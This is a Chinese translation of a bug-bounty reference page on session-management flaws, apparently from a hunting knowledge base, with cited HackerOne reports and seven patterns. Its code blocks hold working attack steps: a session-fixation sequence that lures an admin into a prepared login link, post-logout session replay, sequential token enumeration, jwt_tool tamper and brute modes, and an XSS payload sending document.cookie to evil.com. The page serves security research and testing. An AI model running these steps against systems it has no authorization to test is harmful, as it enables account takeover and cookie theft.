> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-session.md](../../disclosed-reports/hunt-session.md)

# 已公开披露报告：会话管理

模式库基于公开漏洞赏金报告构建。**以下引用的 2 篇**均可点击且内容经核实；其余模式来自公开披露的操作者知识。本技能的 `report_count` 此前在没有支撑语料库的情况下断言，现按本目录 README 的约定，核对为实际引用的数量（2）。会话处理漏洞通常披露在更广泛的发现项中（依附于 XSS 的会话固定、账户接管链中的登出缺陷），因此可单独引用的报告很少，数量有意保持较小。

---

## 引用公开示例

### 会话标识符登录时不轮换，登出时不销毁

- **来源：** 同一平台构建的多个附加应用存在会话固定，会话 ID 在认证后仍然存活（<https://hackerone.com/reports/423136>，H1-514）；以及一个市场平台在登出时仅在客户端清除 cookie，但服务端会话仍然存活，因此旧 cookie 仍可通过认证（<https://hackerone.com/reports/1162443>，$500）。
- **模式形态：** 会话 ID 在认证前签发且权限变化时从不轮换，或者登出仅删除客户端 cookie，而服务器保留会话记录有效直至过期。两者对功能测试都不可见，但对重放显而易见。
- **关键技巧：** 捕获登录前的 cookie，完成认证，然后重放旧值；接着登出并将登出后的 cookie 针对已认证端点重放。在多个应用共用一个 cookie 域的环境中，跨应用重放；那里的固定窗口最宽。
- **为何重要：** 在共享或已被入侵的机器上，它将一次性的 cookie 窃取转化为持久访问，并且是 XSS 发现项的标准尾段。

## 模式 1：会话固定 → 管理员接管（严重，$7,500）

**端点：** 登录表单；服务器接受认证前的 `PHPSESSID` cookie 且不会在登录时重新生成。

**攻击：**

```bash
# Step 1: Set attacker-controlled session ID (pre-auth request)
curl -s -c - https://target.com/login \
  -H "Cookie: PHPSESSID=attacker-controlled-12345" > /dev/null

# Step 2: Social engineer admin to open:
# https://target.com/login?PHPSESSID=attacker-controlled-12345

# Step 3: After admin logs in with attacker's session ID, use it:
curl -s https://target.com/admin \
  -H "Cookie: PHPSESSID=attacker-controlled-12345"
# Returns admin panel content
```

**根本原因：** PHP `session_start()` 在认证成功后未调用 `session_regenerate_id(true)`。

**影响：** 任何打开构造登录链接的用户都会被 ATO。

---

## 模式 2：登出后会话未失效（高危，$3,000）

**测试：**

```bash
# 1. Login
SESSION=$(curl -s -c - -X POST https://target.com/api/login \
  -d '{"email":"test@test.com","password":"pass"}' | \
  grep -i "session" | awk '{print $7}')

# 2. Logout
curl -s -X POST https://target.com/api/logout \
  -H "Cookie: session=$SESSION"

# 3. Use old session
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
  https://target.com/api/me -H "Cookie: session=$SESSION")
echo "Post-logout status: $STATUS"
# Expected: 401. Got: 200 → VULNERABLE
```

**根本原因：** 登出时未清除服务端会话存储；仅删除了客户端 cookie。

---

## 模式 3：修改密码后会话依然存活（高危，$4,000）

**场景：** 攻击者已窃取会话（通过 XSS、网络嗅探或 MITM）。受害者修改密码。旧会话应被失效。

**测试：** 同时使用两个浏览器。当浏览器 B 修改密码时，浏览器 A 的会话应被失效。

**影响：** 持久性 ATO；修改密码对受害者没有帮助。

---

## 模式 4：可预测的顺序会话令牌（高危，$5,000）

**观测到的令牌：**

```
Session 1: a1b2c3d400000001
Session 2: a1b2c3d400000002
Session 3: a1b2c3d400000003
```

**攻击：** 注册，获取会话令牌，递增最后 8 个十六进制数字 → 枚举其他用户的会话。

**影响：** 约 10,000 次尝试即可猜出任何用户的会话。

---

## 模式 5：缺少 HttpOnly → XSS cookie 窃取（中危，$1,500）

**Set-Cookie 响应头：**

```
Set-Cookie: session=TOKEN123; Path=/; SameSite=Lax
```

**缺失：** `HttpOnly` 标志

**XSS payload：**

```javascript
fetch('https://evil.com/steal?c=' + encodeURIComponent(document.cookie));
```

**说明：** 这是串联发现项；应作为 XSS 发现项的一部分报告，而非单独报告。

---

## 模式 6：无过期时间的 JWT → 永久会话（高危，$2,500）

**解码后的 JWT payload：**

```json
{
  "userId": 12345,
  "role": "admin",
  "iat": 1640000000
}
```

**缺失：** `exp`（过期时间）声明。

**影响：** 被窃取的 JWT 提供永久访问。登出时无法撤销。

**测试：**

```bash
# Login, capture JWT
JWT="eyJ..."

# Logout (client-side only)
# Wait 24 hours, then:
curl -s https://target.com/api/me -H "Authorization: Bearer $JWT"
# If returns 200 → no expiry
```

---

## 模式 7：通过 HTTP 传输会话 cookie（低危，$300）

**Set-Cookie：**

```
Set-Cookie: auth=TOKEN; Path=/; HttpOnly; SameSite=Lax
```

**缺失：** `Secure` 标志

**影响：** 若存在混合内容页面或可通过 HTTP 访问的子域，cookie 会经由 HTTP 传输。

---

## 工具参考

```bash
# JWT analysis
jwt_tool TOKEN -T   # tamper mode (alg:none, HS256 brute)
jwt_tool TOKEN -d   # decode and display all claims

# Session entropy analysis
for i in $(seq 1 10); do
  curl -sI https://target.com/ | grep -i "set-cookie" | grep -oP 'session=\K[^;]+'
done

# Cookie attribute check
curl -sI https://target.com/ | grep -i "set-cookie"
# Verify: HttpOnly, Secure, SameSite=Strict/Lax present
```
